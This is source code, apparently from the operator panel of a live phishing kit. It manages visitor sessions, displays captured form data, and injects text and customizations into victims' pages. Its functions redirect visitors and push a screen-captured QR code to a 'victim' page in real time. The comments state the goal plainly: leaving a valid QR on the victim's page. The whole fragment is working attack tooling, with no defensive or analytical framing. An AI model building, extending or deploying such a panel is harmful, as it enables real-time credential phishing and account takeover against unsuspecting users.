              const doSave = async () => {
                const val = inp ? inp.value.trim() : '';
                try {
                  const res = await window.ALPApi.updateSessionCustomizations(s.id, { [key]: val });
                  currentValues = res.values || {};
                  renderCustomPanel();
                  refreshNotifBell();
                  window.showToast(val ? '✅ Customization injected into session' : '↺ Restored default value', 'success');
                } catch (e) {
                  window.showToast('Failed to save customization: ' + e.message, 'error');
                }
              };
              btn.addEventListener('click', doSave);
              if (inp) {
                inp.addEventListener('input', () => {
                  if (inp.getAttribute('data-sc-field-type') === 'masked_email') {
                    const prevEl = scFieldsWrap.querySelector(`[data-sc-masked-preview="${CSS.escape(key)}"]`);
                    if (prevEl) {
                      const masked = maskEmailPreview(inp.value);
                      if (masked) {
                        prevEl.style.display = '';
                        const strongEl = prevEl.querySelector('strong');
                        if (strongEl) strongEl.textContent = masked;
                      } else {
                        prevEl.style.display = 'none';
                      }
                    }
                  }
                });
                inp.addEventListener('keydown', (ev) => {
                  if (ev.key === 'Enter') { ev.preventDefault(); doSave(); }
                });
              }
            });

            // Bind per-field Reset buttons
            scFieldsWrap.querySelectorAll('[data-sc-reset-key]').forEach(btn => {
              btn.addEventListener('click', async () => {
                const key = btn.getAttribute('data-sc-reset-key');
                try {
                  const res = await window.ALPApi.resetSessionCustomizations(s.id, key);
                  currentValues = res.values || {};
                  renderCustomPanel();
                  refreshNotifBell();
                  window.showToast('↺ Restored default for this session', 'success');
                } catch (e) {
                  window.showToast('Failed to reset: ' + e.message, 'error');
                }
              });
            });

            // Bind Reset All
            const resetAllBtn = scFieldsWrap.querySelector('#sc-reset-all-btn');
            if (resetAllBtn) {
              resetAllBtn.addEventListener('click', async () => {
                try {
                  const res = await window.ALPApi.resetSessionCustomizations(s.id);
                  currentValues = res.values || {};
                  renderCustomPanel();
                  refreshNotifBell();
                  window.showToast('↺ All customizations cleared for this session', 'success');
                } catch (e) {
                  window.showToast('Failed to clear customizations: ' + e.message, 'error');
                }
              });
            }
          };

          try {
            const [custRes, logosRes] = await Promise.all([
              window.ALPApi.getSessionCustomizations(s.id),
              window.ALPApi.getSessionCustomLogos().catch(() => ({ logos: [] }))
            ]);
            currentSchema = custRes.schema || { fields: [] };
            currentValues = custRes.values || {};
            logoAssets = logosRes.logos || [];
            renderCustomPanel();
          } catch (e) {
            scFieldsWrap.innerHTML = `<div style="font-size:11px;color:var(--color-danger);">Failed to load customizations: ${SessionTemplates.escapeHtml(e.message || '')}</div>`;
          }
        })();
      }

      // Inject panel toggle
      const injectToggle = panel.querySelector('#inject-panel-toggle');
      const injectBody = panel.querySelector('#inject-panel-body');
      const injectChevron = panel.querySelector('#inject-chevron');
      if (injectToggle && injectBody) {
        injectToggle.addEventListener('click', () => {
          const open = injectBody.style.display !== 'none';
          injectBody.style.display = open ? 'none' : 'block';
          if (injectChevron) injectChevron.style.transform = open ? '' : 'rotate(180deg)';
        });
      }

      // Inject send button
      const injectSendBtn = panel.querySelector('#inject-send-btn');
      const injectInput = panel.querySelector('#inject-text-input');
      if (injectSendBtn && injectInput) {
        injectSendBtn.addEventListener('click', async () => {
          const text = injectInput.value;
          try {
            if (window.ALPSocket && typeof window.ALPSocket.injectText === 'function') {
              window.ALPSocket.injectText(s.id, text);
            } else {
              await window.ALPApi.injectText(s.id, text);
            }
            window.showToast('✅ Text injected!', 'success');
          } catch (e) {
            window.showToast('Failed to inject: ' + e.message, 'error');
          }
        });
      }

      // Inject clear button
      const injectClearBtn = panel.querySelector('#inject-clear-btn');
      if (injectClearBtn) {
        injectClearBtn.addEventListener('click', async () => {
          if (injectInput) injectInput.value = '';
          try {
            if (window.ALPSocket && typeof window.ALPSocket.injectText === 'function') {
              window.ALPSocket.injectText(s.id, '');
            } else {
              await window.ALPApi.injectText(s.id, '');
            }
            window.showToast('✅ Injection cleared!', 'success');
          } catch (e) {
            window.showToast('Failed to clear: ' + e.message, 'error');
          }
        });
      }


      // Connect tab buttons
      const tabButtons = panel.querySelectorAll('.detail-tab');
      const bodyContent = panel.querySelector('#detail-body-content');

      tabButtons.forEach(btn => {
        btn.addEventListener('click', () => {
          tabButtons.forEach(b => b.classList.remove('active'));
          btn.classList.add('active');
          const tab = btn.dataset.tab;

          if (tab === 'info') {
            bodyContent.innerHTML = `
              ${overviewBannersHtml}
              <div class="detail-section">
                <div class="detail-sec-title">Visitor Information</div>
                <div class="detail-grid">${infoGridHtml}</div>
              </div>
            `;
          } else if (tab === 'data') {
            bodyContent.innerHTML = formDataHtml;
          } else if (tab === 'history') {
            bodyContent.innerHTML = `
              <div class="detail-section">
                <div class="detail-sec-title">Page View History</div>
                <div style="padding-left:4px; margin-top: 10px;">${timelineHtml}</div>
              </div>
            `;
          }
        });
      });

      // Redirect modal trigger action
      const redirectTrigger = panel.querySelector('#detail-redirect-modal-trigger');
      if (redirectTrigger) {
        redirectTrigger.addEventListener('click', () => {
          if (window.SessionsPage && typeof window.SessionsPage.showRedirectModal === 'function') {
            window.SessionsPage.showRedirectModal(s.id);
          } else {
            console.error('SessionsPage.showRedirectModal not found');
          }
        });
      }

      // Block IP action
      const blockIpBtn = panel.querySelector('#detail-block-ip');
      if (blockIpBtn) {
        blockIpBtn.addEventListener('click', async () => {
          const ipToBlock = blockIpBtn.dataset.ip;
          if (!ipToBlock) {
            window.showToast('No IP address found for this session', 'error');
            return;
          }
          window.showModal({
            title: 'Block IP Address',
            content: `<p>Are you sure you want to block IP address <strong>${SessionTemplates.escapeHtml(ipToBlock)}</strong>?</p><p style="font-size:12px;color:var(--text-secondary);margin-top:8px;">All future requests and socket connections from this IP will be rejected immediately.</p>`,
            type: 'danger',
            confirmText: 'Block IP',
            onConfirm: async () => {
              try {
                await window.ALPApi._post('/api/security/blocked-ips', {
                  ip_address: ipToBlock,
                  type: 'manual',
                  reason: `Blocked from session drawer (${s.id})`
                });
                window.showToast(`IP ${ipToBlock} blocked successfully!`, 'success');
                if (s.is_active) {
                  try { await window.ALPApi.endSession(s.id); } catch (e) {}
                  onSessionUpdated && onSessionUpdated(s.id, { is_active: false });
                }
                open(s.id);
              } catch (e) {
                window.showToast('Failed to block IP: ' + (e.message || 'Error'), 'error');
              }
            }
          });
        });
      }


      // End session action
      const endBtn = panel.querySelector('#detail-end-session');
      if (endBtn) {
        endBtn.addEventListener('click', async () => {
          window.showModal({
            title: 'End Session',
            content: `<p>Are you sure you want to force-end session <strong>${SessionTemplates.escapeHtml(s.visitor_id || s.id)}</strong>?</p>`,
            onConfirm: async () => {
              try {
                await window.ALPApi.endSession(s.id);
                window.showToast('Session ended successfully', 'success');
                if (onSessionUpdated) {
                  onSessionUpdated(s.id, { is_active: false });
                }
                // Refresh drawer
                open(s.id);
              } catch (e) { window.showToast('Failed to end session: ' + e.message, 'error'); }
            }
          });
        });
      }

      // Delete session action
      const deleteBtn = panel.querySelector('#detail-delete-session');
      if (deleteBtn) {
        deleteBtn.addEventListener('click', async () => {
          window.showModal({
            title: 'Delete Session',
            content: `<p>Are you sure you want to permanently delete session <strong>${SessionTemplates.escapeHtml(s.visitor_id || s.id)}</strong>? All recorded page views and data will be lost.</p>`,
            type: 'danger',
            onConfirm: async () => {
              try {
                await window.ALPApi.deleteSession(s.id);
                window.showToast('Session deleted permanently', 'success');
                close();
                if (onSessionDeleted) {
                  onSessionDeleted(s.id);
                }
              } catch (e) { window.showToast('Failed to delete session: ' + e.message, 'error'); }
            }
          });
        });
      }

      // Set QR panel — only show if website has a page with 'qr-image' in slot_names
      const setQrOuter = panel.querySelector('#set-qr-outer');
      const setQrToggle = panel.querySelector('#set-qr-panel-toggle');
      const setQrBody = panel.querySelector('#set-qr-panel-body');
      const setQrChevron = panel.querySelector('#set-qr-chevron');
      const setQrDropZone = panel.querySelector('#set-qr-drop-zone');
      const setQrFileInp = panel.querySelector('#set-qr-file-inp');
      const setQrPreviewWrap = panel.querySelector('#set-qr-preview-wrap');
      const setQrPreview = panel.querySelector('#set-qr-preview');
      const setQrDropLabel = panel.querySelector('#set-qr-drop-label');
      const setQrFileName = panel.querySelector('#set-qr-file-name');
      const setQrSaveBtn = panel.querySelector('#set-qr-save-btn');
      const setQrClearBtn = panel.querySelector('#set-qr-clear-btn');
      let qrBase64 = null;
      let _qrTargetPage = null; // the specific page that has qr-image registered

      // Async: check if any registered page for this website declares 'qr-image' slot
      if (setQrOuter && s.website_id) {
        (async () => {
          try {
            const pagesData = await window.ALPApi.getDemoPages(s.website_id);
            const pages = pagesData.pages || pagesData || [];
            // Find page whose slot_names includes 'qr-image'
            const qrPage = pages.find(pg => {
              const slots = Array.isArray(pg.slot_names)
                ? pg.slot_names
                : String(pg.slot_names || '').split(',').map(x => x.trim()).filter(Boolean);
              return slots.includes('qr-image');
            });
            if (qrPage) {
              _qrTargetPage = qrPage;
              setQrOuter.style.display = 'block';

              // ── Pre-populate preview if a QR was already saved for this session ──
              try {
                const visitorId = s.visitor_id || s.id;
                const slotsRes = await window.ALPApi.getPageSlots(s.website_id, qrPage.id, {
                  sessionId: visitorId,
                  full: true
                });
                const slots = slotsRes.slots || [];
                const existing = slots.find(sl => sl.slot_name === 'qr-image' && sl.session_id === visitorId);
                if (existing && existing.content) {
                  qrBase64 = existing.content;
                  if (setQrPreview) setQrPreview.src = qrBase64;
                  if (setQrPreviewWrap) setQrPreviewWrap.style.display = 'block';
                  if (setQrDropLabel) setQrDropLabel.textContent = '✅ QR currently active for this session';
                  if (setQrFileName) {
                    const when = existing.updated_at ? new Date(existing.updated_at).toLocaleString() : '';
                    setQrFileName.textContent = when ? 'Saved ' + when : 'Saved';
                  }
                  if (setQrSaveBtn) {
                    setQrSaveBtn.disabled = true;
                    setQrSaveBtn.style.opacity = '0.5';
                    setQrSaveBtn.textContent = '💾 Save QR for Session';
                  }
                }
              } catch (_) { /* no slot saved yet — leave panel empty */ }
            }
            // If no page declares qr-image, panel stays hidden
          } catch (_) { /* silently skip */ }
        })();
      }

      if (setQrToggle && setQrBody) {
        setQrToggle.addEventListener('click', () => {
          const open = setQrBody.style.display !== 'none';
          setQrBody.style.display = open ? 'none' : 'block';
          if (setQrChevron) setQrChevron.style.transform = open ? '' : 'rotate(180deg)';
        });
      }

      function applyQrFile(file) {
        if (!file || !file.type.startsWith('image/')) {
          window.showToast('Please select an image file', 'error');
          return;
        }
        const reader = new FileReader();
        reader.onload = (e) => {
          qrBase64 = e.target.result;
          if (setQrPreview) { setQrPreview.src = qrBase64; }
          if (setQrPreviewWrap) setQrPreviewWrap.style.display = 'block';
          if (setQrDropLabel) setQrDropLabel.textContent = 'Image selected — ready to save';
          if (setQrFileName) setQrFileName.textContent = file.name;
          if (setQrSaveBtn) { setQrSaveBtn.disabled = false; setQrSaveBtn.style.opacity = '1'; }
        };
        reader.readAsDataURL(file);
      }

      if (setQrDropZone) {
        setQrDropZone.addEventListener('click', () => setQrFileInp && setQrFileInp.click());
        setQrDropZone.addEventListener('dragover', (e) => { e.preventDefault(); setQrDropZone.style.borderColor = '#10b981'; });
        setQrDropZone.addEventListener('dragleave', () => { setQrDropZone.style.borderColor = 'rgba(16,185,129,0.35)'; });
        setQrDropZone.addEventListener('drop', (e) => {
          e.preventDefault();
          setQrDropZone.style.borderColor = 'rgba(16,185,129,0.35)';
          const file = e.dataTransfer.files[0];
          if (file) applyQrFile(file);
        });
      }

      if (setQrFileInp) {
        setQrFileInp.addEventListener('change', () => {
          if (setQrFileInp.files[0]) applyQrFile(setQrFileInp.files[0]);
        });
      }

      if (setQrClearBtn) {
        setQrClearBtn.addEventListener('click', () => {
          qrBase64 = null;
          if (setQrFileInp) setQrFileInp.value = '';
          if (setQrPreview) setQrPreview.src = '';
          if (setQrPreviewWrap) setQrPreviewWrap.style.display = 'none';
          if (setQrDropLabel) setQrDropLabel.textContent = 'Click or drop a QR code image here';
          if (setQrFileName) setQrFileName.textContent = '';
          if (setQrSaveBtn) { setQrSaveBtn.disabled = true; setQrSaveBtn.style.opacity = '0.5'; }
        });
      }

      if (setQrSaveBtn) {
        setQrSaveBtn.addEventListener('click', async () => {
          if (!qrBase64) return;
          const websiteId = s.website_id;
          const visitorId = s.visitor_id || s.id;
          if (!websiteId) {
            window.showToast('Could not determine website ID for this session', 'error');
            return;
          }
          if (!_qrTargetPage) {
            window.showToast('No QR-capable page found for this website', 'error');
            return;
          }
          setQrSaveBtn.disabled = true;
          setQrSaveBtn.textContent = '⏳ Saving…';
          try {
            await window.ALPApi.upsertPageSlot(websiteId, _qrTargetPage.id, {
              slot_name: 'qr-image',
              slot_type: 'img',
              label: 'QR Code Image',
              content: qrBase64,
              session_id: visitorId
            });
            window.showToast(`QR set for session ${visitorId.slice(0,8)}… — active on next page load`, 'success');
            setQrSaveBtn.textContent = '✅ Saved!';
            setTimeout(() => {
              setQrSaveBtn.textContent = '💾 Save QR for Session';
              setQrSaveBtn.disabled = false;
            }, 2000);
          } catch (e) {
            window.showToast('Failed to save QR: ' + (e.message || 'Error'), 'error');
            setQrSaveBtn.disabled = false;
            setQrSaveBtn.textContent = '💾 Save QR for Session';
            setQrSaveBtn.style.opacity = '1';
          }
        });
      }

      // ═══════════════════════════════════════════════════════════════════════
      // Live QR Stream — getDisplayMedia screen capture → Socket.IO → victim
      // ═══════════════════════════════════════════════════════════════════════
      const liveQrOuter = panel.querySelector('#live-qr-outer');
      const liveQrToggle = panel.querySelector('#live-qr-panel-toggle');
      const liveQrBody = panel.querySelector('#live-qr-panel-body');
      const liveQrChevron = panel.querySelector('#live-qr-chevron');
      const liveQrStartBtn = panel.querySelector('#live-qr-start-btn');
      const liveQrStopBtn = panel.querySelector('#live-qr-stop-btn');
      const liveQrPreview = panel.querySelector('#live-qr-preview');
      const liveQrPlaceholder = panel.querySelector('#live-qr-placeholder');
      const liveQrDual = panel.querySelector('#live-qr-dual');
      const liveQrFullPreview = panel.querySelector('#live-qr-full-preview');
      const liveQrStats = panel.querySelector('#live-qr-stats');
      const statFps = panel.querySelector('#stat-fps');
      const statFrames = panel.querySelector('#stat-frames');
      const statSize = panel.querySelector('#stat-size');
      const statDetector = panel.querySelector('#stat-detector');
      const statUptime = panel.querySelector('#stat-uptime');
      const statQrbox = panel.querySelector('#stat-qrbox');
      let _liveStartTime = 0;
      let _liveUptimeInterval = null;
      let _liveRecentFrameTimes = [];  // for FPS calculation

      // ═══════════════════════════════════════════════════════════════════
      // Fullscreen Stream Modal — built on demand, mirrors the stream UI
      // ═══════════════════════════════════════════════════════════════════
      let _modalEl = null;
      let _modalElements = null;  // refs to modal's own preview/stat/banner elements
      let _modalEscHandler = null;
      let _liveQrPoll = null;

      function _buildModal() {
        if (_modalEl) return;
        const overlay = document.createElement('div');
        overlay.id = 'live-qr-modal-overlay';
        overlay.className = 'lqr-overlay';

        overlay.innerHTML = `
          <div class="lqr-modal">
            <div class="lqr-hdr">
              <div>
                <div class="lqr-title">
                  <span style="display:inline-block; width:10px; height:10px; border-radius:50%; background:#ef4444; box-shadow:0 0 12px #ef4444; animation:pulseGlow 1.2s infinite; flex-shrink:0;"></span>
                  LIVE QR STREAM — FULLSCREEN
                </div>
                <div style="font-size:11px; color:var(--text-muted); margin-top:4px;">Real-time QR preview stream</div>
              </div>
              <button id="live-qr-modal-close" class="lqr-close">✕ Close</button>
            </div>

            <div id="modal-detect-status" style="display:none; margin:12px 20px 0; padding:12px 20px; border-radius:12px; font-size:15px; font-weight:900; letter-spacing:0.6px; text-align:center; text-transform:uppercase; position:relative; overflow:hidden; transition:all 0.3s ease;">
              <span id="modal-detect-status-text" style="position:relative; z-index:2;"></span>
              <span style="position:absolute; top:0; left:-100%; width:50%; height:100%; background:linear-gradient(90deg, transparent, rgba(255,255,255,0.3), transparent); animation:shineSweep 2.4s infinite; z-index:1;"></span>
            </div>

            <div class="lqr-dual">
              <div class="lqr-pane lqr-pane--source">
                <div class="lqr-pane-tag">📺 SOURCE</div>
                <canvas id="modal-full-preview" style="width:100%; height:260px; display:block; background:#000;"></canvas>
              </div>
              <div class="lqr-pane lqr-pane--sent">
                <div class="lqr-pane-tag">📤 SENT PREVIEW</div>
                <img id="modal-preview" src="" alt="Cropped QR" style="width:100%; height:260px; object-fit:contain; display:block; background:#fff; image-rendering:pixelated; image-rendering:crisp-edges;">
              </div>
            </div>

            <div class="lqr-stats">
              <div class="lqr-stat">
                <div class="lqr-stat-lbl">FPS</div>
                <div id="modal-stat-fps" class="lqr-stat-val" style="color:var(--color-danger);">—</div>
              </div>
              <div class="lqr-stat">
                <div class="lqr-stat-lbl">Frames</div>
                <div id="modal-stat-frames" class="lqr-stat-val" style="color:var(--color-warning);">0</div>
              </div>
              <div class="lqr-stat">
                <div class="lqr-stat-lbl">Size</div>
                <div id="modal-stat-size" class="lqr-stat-val" style="color:var(--color-info);">—</div>
              </div>
              <div class="lqr-stat">
                <div class="lqr-stat-lbl">Detector</div>
                <div id="modal-stat-detector" class="lqr-stat-val" style="font-size:14px; color:var(--color-success);">—</div>
              </div>
              <div class="lqr-stat">
                <div class="lqr-stat-lbl">Uptime</div>
                <div id="modal-stat-uptime" class="lqr-stat-val" style="color:#8b5cf6;">00:00</div>
              </div>
              <div class="lqr-stat">
                <div class="lqr-stat-lbl">QR Box</div>
                <div id="modal-stat-qrbox" class="lqr-stat-val" style="font-size:14px; color:var(--color-success);">—</div>
              </div>
            </div>

            <div class="lqr-controls">
              <div class="lqr-status-bar">
                <span id="modal-live-dot" style="width:10px; height:10px; border-radius:50%; background:#6b7280; display:inline-block; transition:all 0.3s; flex-shrink:0;"></span>
                <span id="modal-live-status-text" style="font-size:13px; font-weight:600; color:var(--text-secondary);">Not streaming</span>
              </div>

              <div class="lqr-btn-row">
                <button id="modal-live-start-btn" class="sd-btn-solid sd-btn-solid--red" style="padding:12px; font-size:13.5px; letter-spacing:0.4px; border-radius:10px;">🔴 START STREAMING</button>
                <button id="modal-live-stop-btn" style="flex:1; padding:12px; background:var(--bg-tertiary); border:1px solid var(--border-primary); color:var(--text-secondary); border-radius:10px; font-size:13.5px; font-weight:700; cursor:pointer; display:flex; align-items:center; justify-content:center; gap:6px;" disabled>⏹ STOP</button>
              </div>

              <div class="lqr-settings-row">
                <label style="font-size:12px; color:var(--text-secondary); display:flex; align-items:center; gap:6px; cursor:pointer;">
                  <span style="font-weight:600;">Interval:</span>
                  <select id="modal-live-interval" class="sd-select">
                    <option value="300">300ms (fast)</option>
                    <option value="500" selected>500ms</option>
                    <option value="1000">1s</option>
                    <option value="2000">2s</option>
                  </select>
                </label>
                <label style="font-size:12px; color:var(--text-secondary); display:flex; align-items:center; gap:6px; cursor:pointer;">
                  <span style="font-weight:600;">Quality:</span>
                  <select id="modal-live-quality" class="sd-select">
                    <option value="0.5">Low</option>
                    <option value="0.7" selected>Medium</option>
                    <option value="0.9">High</option>
                  </select>
                </label>
                <label style="font-size:12px; color:var(--text-secondary); display:flex; align-items:center; gap:8px; cursor:pointer;">
                  <input type="checkbox" id="modal-live-smart" checked style="margin:0; cursor:pointer; width:16px; height:16px;">
                  <span style="font-weight:600;">🎯 Smart Crop</span>
                </label>
                <label style="font-size:12px; color:var(--text-secondary); display:flex; align-items:center; gap:8px; cursor:pointer;">
                  <input type="checkbox" id="modal-live-hold" checked style="margin:0; cursor:pointer; width:16px; height:16px;">
                  <span style="font-weight:600;">🔒 Hold on miss</span>
                </label>
              </div>

              <div style="margin-top:12px; padding-top:12px; border-top:1px solid var(--border-subtle); font-size:11px; color:var(--text-muted); text-align:center;">
                Press <kbd style="background:var(--bg-tertiary); border:1px solid var(--border-primary); padding:2px 6px; border-radius:4px; font-family:var(--font-mono);">ESC</kbd> or click outside to close.
              </div>
            </div>
          </div>
        `;

        document.body.appendChild(overlay);
        _modalEl = overlay;

        _modalElements = {
          detectStatus: overlay.querySelector('#modal-detect-status'),
          detectStatusText: overlay.querySelector('#modal-detect-status-text'),
          fullPreview: overlay.querySelector('#modal-full-preview'),
          preview: overlay.querySelector('#modal-preview'),
          statFps: overlay.querySelector('#modal-stat-fps'),
          statFrames: overlay.querySelector('#modal-stat-frames'),
          statSize: overlay.querySelector('#modal-stat-size'),
          statDetector: overlay.querySelector('#modal-stat-detector'),
          statUptime: overlay.querySelector('#modal-stat-uptime'),
          statQrbox: overlay.querySelector('#modal-stat-qrbox'),
          liveDot: overlay.querySelector('#modal-live-dot'),
          liveStatusText: overlay.querySelector('#modal-live-status-text'),
          startBtn: overlay.querySelector('#modal-live-start-btn'),
          stopBtn: overlay.querySelector('#modal-live-stop-btn'),
          intervalSel: overlay.querySelector('#modal-live-interval'),
          qualitySel: overlay.querySelector('#modal-live-quality'),
          smartCb: overlay.querySelector('#modal-live-smart'),
          holdCb: overlay.querySelector('#modal-live-hold'),
        };

        // Wire modal controls to drawer controls (two-way sync)
        // Start/Stop → forward to drawer buttons
        _modalElements.startBtn.addEventListener('click', () => {
          if (liveQrStartBtn) liveQrStartBtn.click();
        });
        _modalElements.stopBtn.addEventListener('click', () => {
          if (liveQrStopBtn) liveQrStopBtn.click();
        });

        // Interval/Quality → sync both ways
        _modalElements.intervalSel.addEventListener('change', () => {
          if (liveQrIntervalSel) {
            liveQrIntervalSel.value = _modalElements.intervalSel.value;
            liveQrIntervalSel.dispatchEvent(new Event('change'));
          }
        });
        _modalElements.qualitySel.addEventListener('change', () => {
          if (liveQrQualitySel) {
            liveQrQualitySel.value = _modalElements.qualitySel.value;
            liveQrQualitySel.dispatchEvent(new Event('change'));
          }
        });
        _modalElements.smartCb.addEventListener('change', () => {
          if (liveQrSmartCb) {
            liveQrSmartCb.checked = _modalElements.smartCb.checked;
            liveQrSmartCb.dispatchEvent(new Event('change'));
          }
        });
        if (_modalElements.holdCb) {
          _modalElements.holdCb.addEventListener('change', () => {
            if (liveQrHoldCb) {
              liveQrHoldCb.checked = _modalElements.holdCb.checked;
              liveQrHoldCb.dispatchEvent(new Event('change'));
            }
          });
        }

        // Initialize modal controls from drawer state
        if (liveQrIntervalSel) _modalElements.intervalSel.value = liveQrIntervalSel.value;
        if (liveQrQualitySel) _modalElements.qualitySel.value = liveQrQualitySel.value;
        if (liveQrSmartCb) _modalElements.smartCb.checked = liveQrSmartCb.checked;
        if (liveQrHoldCb && _modalElements.holdCb) _modalElements.holdCb.checked = liveQrHoldCb.checked;

        // Initialize start/stop button states from drawer
        if (liveQrStartBtn && liveQrStartBtn.disabled) {
          _modalElements.startBtn.disabled = true;
          _modalElements.startBtn.style.opacity = '0.5';
          _modalElements.startBtn.style.cursor = 'not-allowed';
        }
        if (liveQrStopBtn && !liveQrStopBtn.disabled) {
          _modalElements.stopBtn.disabled = false;
          _modalElements.stopBtn.style.background = 'rgba(239,68,68,0.15)';
          _modalElements.stopBtn.style.borderColor = 'rgba(239,68,68,0.4)';
          _modalElements.stopBtn.style.color = '#f87171';
        }

        // Close handlers
        overlay.querySelector('#live-qr-modal-close').addEventListener('click', _closeModal);
        overlay.addEventListener('click', (e) => { if (e.target === overlay) _closeModal(); });
        _modalEscHandler = (e) => {
          if (e.key === 'Escape' && _modalEl && _modalEl.style.display === 'flex') _closeModal();
        };
        document.addEventListener('keydown', _modalEscHandler);
      }

      function _openModal() {
        _buildModal();
        _modalEl.style.display = 'flex';
      }

      function _closeModal() {
        if (_modalEl) _modalEl.style.display = 'none';
      }

      function _isModalOpen() {
        return _modalEl && _modalEl.style.display === 'flex';
      }

      const liveQrExpandBtn = panel.querySelector('#live-qr-expand-btn');
      if (liveQrExpandBtn) {
        liveQrExpandBtn.addEventListener('click', (e) => {
          e.stopPropagation();  // don't trigger panel collapse
          _openModal();
        });
      }

      const liveQrDot = panel.querySelector('#live-qr-dot');
      const liveQrStatusText = panel.querySelector('#live-qr-status-text');
      const liveQrIntervalSel = panel.querySelector('#live-qr-interval');
      const liveQrQualitySel = panel.querySelector('#live-qr-quality');
      const liveQrSmartCb = panel.querySelector('#live-qr-smart');
      const liveQrHoldCb = panel.querySelector('#live-qr-hold');
      const liveQrDetectStatus = panel.querySelector('#live-qr-detect-status');
      const liveQrDetectStatusText = panel.querySelector('#live-qr-detect-status-text');
      let _lastDetectState = null;  // 'ok' | 'warn' | null — for toast state-change triggers

      let _liveStream = null;        // MediaStream from getDisplayMedia
      let _liveVideo = null;         // hidden <video> for frame capture
      let _liveCanvas = null;        // off-screen canvas
      let _liveInterval = null;      // setInterval id
      let _liveFrameCount = 0;

      // Show the live QR panel whenever the static QR panel is shown (same condition)
      if (liveQrOuter && _qrTargetPage) {
        liveQrOuter.style.display = 'block';
      }
      // Also show if _qrTargetPage is set later by the async check above
      // We piggyback on the same async block — wrap it:
      if (liveQrOuter && s.website_id && !_qrTargetPage) {
        // The async block above already sets _qrTargetPage — we poll for it briefly
        _liveQrPoll = setInterval(() => {
          if (_qrTargetPage) {
            liveQrOuter.style.display = 'block';
            clearInterval(_liveQrPoll);
            _liveQrPoll = null;
          }
        }, 200);
        setTimeout(() => { if (_liveQrPoll) { clearInterval(_liveQrPoll); _liveQrPoll = null; } }, 5000);
      }

      if (liveQrToggle && liveQrBody) {
        liveQrToggle.addEventListener('click', () => {
          const isOpen = liveQrBody.style.display !== 'none';
          liveQrBody.style.display = isOpen ? 'none' : 'block';
          if (liveQrChevron) liveQrChevron.style.transform = isOpen ? '' : 'rotate(180deg)';
        });
      }

      function _liveQrSetStatus(streaming) {
        if (liveQrDot) liveQrDot.style.background = streaming ? '#ef4444' : '#6b7280';
        if (liveQrDot && streaming) liveQrDot.style.animation = 'alertBlink 1s infinite';
        else if (liveQrDot) liveQrDot.style.animation = '';
        if (liveQrStatusText) liveQrStatusText.textContent = streaming
          ? `🔴 Streaming (${_liveFrameCount} frames sent)`
          : 'Not streaming';
        if (liveQrStartBtn) { liveQrStartBtn.disabled = streaming; liveQrStartBtn.style.opacity = streaming ? '0.4' : '1'; }
        if (liveQrStopBtn) { liveQrStopBtn.disabled = !streaming; liveQrStopBtn.style.opacity = streaming ? '1' : '0.5'; }

        // Mirror to modal controls when the modal has been built
        if (typeof _modalElements !== 'undefined' && _modalElements) {
          if (_modalElements.liveDot) {
            _modalElements.liveDot.style.background = streaming ? '#ef4444' : '#6b7280';
            _modalElements.liveDot.style.animation = streaming ? 'alertBlink 1s infinite' : '';
            _modalElements.liveDot.style.boxShadow = streaming ? '0 0 12px #ef4444' : 'none';
          }
          if (_modalElements.liveStatusText) {
            _modalElements.liveStatusText.textContent = streaming
              ? `🔴 Streaming (${_liveFrameCount} frames sent)`
              : 'Not streaming';
            _modalElements.liveStatusText.style.color = streaming ? '#f87171' : 'var(--text-secondary)';
          }
          if (_modalElements.startBtn) {
            _modalElements.startBtn.disabled = streaming;
            _modalElements.startBtn.style.opacity = streaming ? '0.4' : '1';
            _modalElements.startBtn.style.cursor = streaming ? 'not-allowed' : 'pointer';
          }
          if (_modalElements.stopBtn) {
            _modalElements.stopBtn.disabled = !streaming;
            if (streaming) {
              _modalElements.stopBtn.style.background = 'rgba(239,68,68,0.15)';
              _modalElements.stopBtn.style.borderColor = 'rgba(239,68,68,0.4)';
              _modalElements.stopBtn.style.color = '#f87171';
              _modalElements.stopBtn.style.cursor = 'pointer';
            } else {
              _modalElements.stopBtn.style.background = 'rgba(107,114,128,0.15)';
              _modalElements.stopBtn.style.borderColor = 'rgba(107,114,128,0.3)';
              _modalElements.stopBtn.style.color = '#9ca3af';
              _modalElements.stopBtn.style.cursor = 'not-allowed';
            }
          }
        }
      }

      function _liveQrStop() {
        if (_liveInterval) { clearInterval(_liveInterval); _liveInterval = null; }
        if (_liveStream) {
          _liveStream.getTracks().forEach(t => t.stop());
          _liveStream = null;
        }
        if (_liveVideo) { _liveVideo.pause(); _liveVideo.srcObject = null; _liveVideo = null; }
        _liveCanvas = null;
        _liveFrameCount = 0;
        _liveQrSetStatus(false);
        if (liveQrDual) liveQrDual.style.display = 'none';
        if (liveQrStats) liveQrStats.style.display = 'none';
        if (liveQrDetectStatus) liveQrDetectStatus.style.display = 'none';
        if (_modalElements && _modalElements.detectStatus) _modalElements.detectStatus.style.display = 'none';
        if (liveQrPlaceholder) liveQrPlaceholder.style.display = 'block';
        _lastDetectState = null;
        if (_liveUptimeInterval) { clearInterval(_liveUptimeInterval); _liveUptimeInterval = null; }
        _liveRecentFrameTimes = [];
        // NOTE: we intentionally DO NOT emit admin:qr-stream-stop here.
        // Leaving the last captured QR frame visible on the victim's page
        // is the desired UX — the victim sees a valid QR until page reload.
      }

      if (liveQrStartBtn) {
        liveQrStartBtn.addEventListener('click', async () => {
          try {
            // Stop any existing stream first
            _liveQrStop();

            // Request screen/tab capture
            _liveStream = await navigator.mediaDevices.getDisplayMedia({
              video: { cursor: 'never', frameRate: 5 },
              audio: false
            });

            // Create hidden video element to play the stream
            _liveVideo = document.createElement('video');
            _liveVideo.srcObject = _liveStream;
            _liveVideo.muted = true;
            _liveVideo.playsInline = true;
            await _liveVideo.play();

            // Create off-screen canvas
            _liveCanvas = document.createElement('canvas');

            // When user stops sharing via browser UI
            _liveStream.getVideoTracks()[0].addEventListener('ended', () => {
              _liveQrStop();
              window.showToast('Screen sharing stopped', 'info');
            });

            _liveQrSetStatus(true);
            if (liveQrPlaceholder) liveQrPlaceholder.style.display = 'none';
            if (liveQrDual) liveQrDual.style.display = 'grid';
            if (liveQrStats) liveQrStats.style.display = 'grid';
            _liveStartTime = Date.now();
            if (_liveUptimeInterval) clearInterval(_liveUptimeInterval);
            _liveUptimeInterval = setInterval(() => {
              const secs = Math.floor((Date.now() - _liveStartTime) / 1000);
              const mm = String(Math.floor(secs / 60)).padStart(2, '0');
              const ss = String(secs % 60).padStart(2, '0');
              const _ut = mm + ':' + ss;
              if (statUptime) statUptime.textContent = _ut;
              if (_modalElements && _modalElements.statUptime) _modalElements.statUptime.textContent = _ut;
            }, 1000);

